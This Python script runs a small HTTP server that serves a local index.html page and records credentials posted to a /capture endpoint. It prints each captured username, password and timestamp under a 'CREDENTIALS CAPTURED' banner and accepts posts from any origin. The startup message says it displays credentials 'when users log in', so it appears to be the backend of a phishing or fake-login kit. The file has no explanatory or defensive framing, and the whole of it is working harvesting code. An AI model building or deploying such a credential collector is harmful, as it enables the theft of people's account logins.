#!/usr/bin/env python3

from http.server import HTTPServer, SimpleHTTPRequestHandler
from urllib.parse import urlparse
import json
import os

class CredentialHandler(SimpleHTTPRequestHandler):
    def do_POST(self):
        print(f'Received POST {self.path}')
        if self.path == '/capture':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length)
            
            try:
                data = json.loads(post_data.decode('utf-8'))
                username = data.get('username', '')
                password = data.get('password', '')
                timestamp = data.get('timestamp', '')
                
                print('\n╔════════════════════════════════════════╗')
                print('║    CREDENTIALS CAPTURED              ║')
                print('╚════════════════════════════════════════╝')
                print(f'Username: {username}')
                print(f'Password: {password}')
                print(f'Timestamp: {timestamp}')
                print('════════════════════════════════════════\n')
                
                # Send response
                response = json.dumps({'success': True, 'message': 'Credentials received'}).encode()
                self.send_response(200)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.send_header('Content-Length', len(response))
                self.end_headers()
                self.wfile.write(response)
            except Exception as e:
                self.send_response(400)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({'error': str(e)}).encode())
        else:
            super().do_POST()
    
    def do_GET(self):
        if self.path == '/':
            self.path = '/index.html'
        return super().do_GET()
    
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

if __name__ == '__main__':
    PORT = 3000
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    
    server = HTTPServer(('localhost', PORT), CredentialHandler)
    print(f'\n🚀 Server is running on http://localhost:{PORT}')
    print('📝 Credentials will be displayed here when users log in\n')
    
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print('\n\nServer stopped.')
        server.server_close()
